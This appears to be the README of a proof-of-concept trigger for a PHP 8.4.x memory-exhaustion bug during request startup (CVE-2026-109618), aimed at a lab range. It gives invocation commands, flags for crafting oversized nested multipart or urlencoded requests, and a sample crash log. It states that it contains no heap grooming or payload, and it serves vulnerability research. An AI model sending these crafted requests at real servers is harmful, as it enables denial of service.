# PoC — `oom_trigger.py`

This is a **trigger**, not an exploit. It builds the request that drives PHP
8.4.x request startup into a memory-limit fatal (CVE-2026-109618) and posts it
at the lab range. It does not contain heap grooming, an ASLR defeat, or a
payload; the README says why.

```
./oom_trigger.py --selftest                      # build + re-parse the body, no network
./oom_trigger.py --check                         # GET /, print SAPI and version
./oom_trigger.py --trigger --parts 300 --depth 40
./oom_trigger.py --trigger --urlencoded --huge-name-bytes 8000000
./oom_trigger.py --trigger --real-file --fill 20000000
```

Options that matter:

| Flag | Effect |
|---|---|
| `--parts N` | number of empty-file nested parts (default 24) |
| `--depth D` | bracket depth per part name (default 4) |
| `--urlencoded` | send one giant field name instead of multipart |
| `--huge-name-bytes N` | size of that field name |
| `--real-file` | add one genuine file part, which is what makes the session extension publish state during parsing |
| `--fill N` | append an `N`-byte field to push the request over the limit |
| `--rounds`, `--pause` | repeat sends and gap them (worker pinning exercises) |

`--selftest` asserts the body has the fields it claims: seven parts for
`--parts 5`, names in the expected order, `filename=""` preserved, no file
data, and a well-formed terminator. It exits non-zero if any assert fails, so
run it before trusting a capture.

What success looks like on the vulnerable build (quoted from the real run):

```
[1/1] 500 Internal Server Error in 0.01s (73698 bytes sent)
$ tail -1 ~/.local/p2s/8.4.26/logs/error_log
... PHP Fatal error:  Allowed memory size of 16777216 bytes exhausted
    (tried to allocate 20480 bytes) in Unknown on line 0
```

The `500` alone proves nothing — a patched build can also return 500 on a
different request. The `in Unknown on line 0` line is the evidence that the
fatal happened during startup.
